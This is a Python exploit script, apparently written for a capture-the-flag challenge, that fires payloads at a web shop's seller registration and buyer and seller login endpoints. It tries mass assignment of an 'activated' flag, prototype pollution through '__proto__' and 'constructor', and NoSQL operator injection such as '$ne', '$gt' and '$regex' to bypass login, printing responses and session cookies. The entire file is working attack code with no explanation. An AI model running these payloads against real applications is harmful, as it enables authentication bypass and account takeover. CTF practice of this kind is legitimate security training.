import requests

BASE_URL = "http://k23cb3ed9be5ca4145b79cab0f5dab33a.playat.flagyard.com"

# 1. Test registration with activated variations
activated_tests = [
    False,
    "false",
    "true",
    "1",
    1,
    [True],
    {"$ne": False},
    {"$ne": "false"},
    {"$gt": ""},
    {"$regex": ".*"},
    {"$exists": True}
]

print("=== 1. TESTING REGISTER SELLER ACTIVATED PAYLOADS ===")
for act in activated_tests:
    user = f"user_{hash(str(act)) & 0xffffff}"
    r = requests.post(f"{BASE_URL}/register/seller", json={
        "username": user,
        "password": "password123",
        "bio": "bio",
        "activated": act
    })
    print(f"activated = {repr(act)} -> Status: {r.status_code}, Body: {r.text[:100]}")

# 2. Test registration with Prototype Pollution / Nested Objects
proto_tests = [
    {"username": "proto1", "password": "pass", "bio": "bio", "__proto__": {"activated": True}},
    {"username": "proto2", "password": "pass", "bio": "bio", "constructor": {"prototype": {"activated": True}}},
]
print("\n=== 2. TESTING PROTOTYPE POLLUTION IN REGISTER ===")
for p in proto_tests:
    r = requests.post(f"{BASE_URL}/register/seller", json=p)
    print(f"Payload: {p} -> Status: {r.status_code}, Body: {r.text[:100]}")

# 3. Test NoSQL Injection in Login
print("\n=== 3. TESTING NOSQL INJECTION IN LOGIN (BUYER & SELLER) ===")
nosql_logins = [
    {"username": {"$gt": ""}, "password": {"$gt": ""}},
    {"username": {"$ne": None}, "password": {"$ne": None}},
    {"username": "admin", "password": {"$gt": ""}},
    {"username": {"$regex": "^admin"}, "password": {"$gt": ""}},
    {"username": {"$regex": "^seller"}, "password": {"$gt": ""}},
    {"username": {"$ne": "1"}, "password": {"$ne": "1"}},
]

for endpoint in ["/login/buyer", "/login/seller"]:
    print(f"--- Endpoint: {endpoint} ---")
    for payload in nosql_logins:
        r = requests.post(f"{BASE_URL}{endpoint}", json=payload)
        print(f"Payload: {payload} -> Status: {r.status_code}, Body: {r.text[:150]}, Cookies: {r.cookies.get_dict()}")
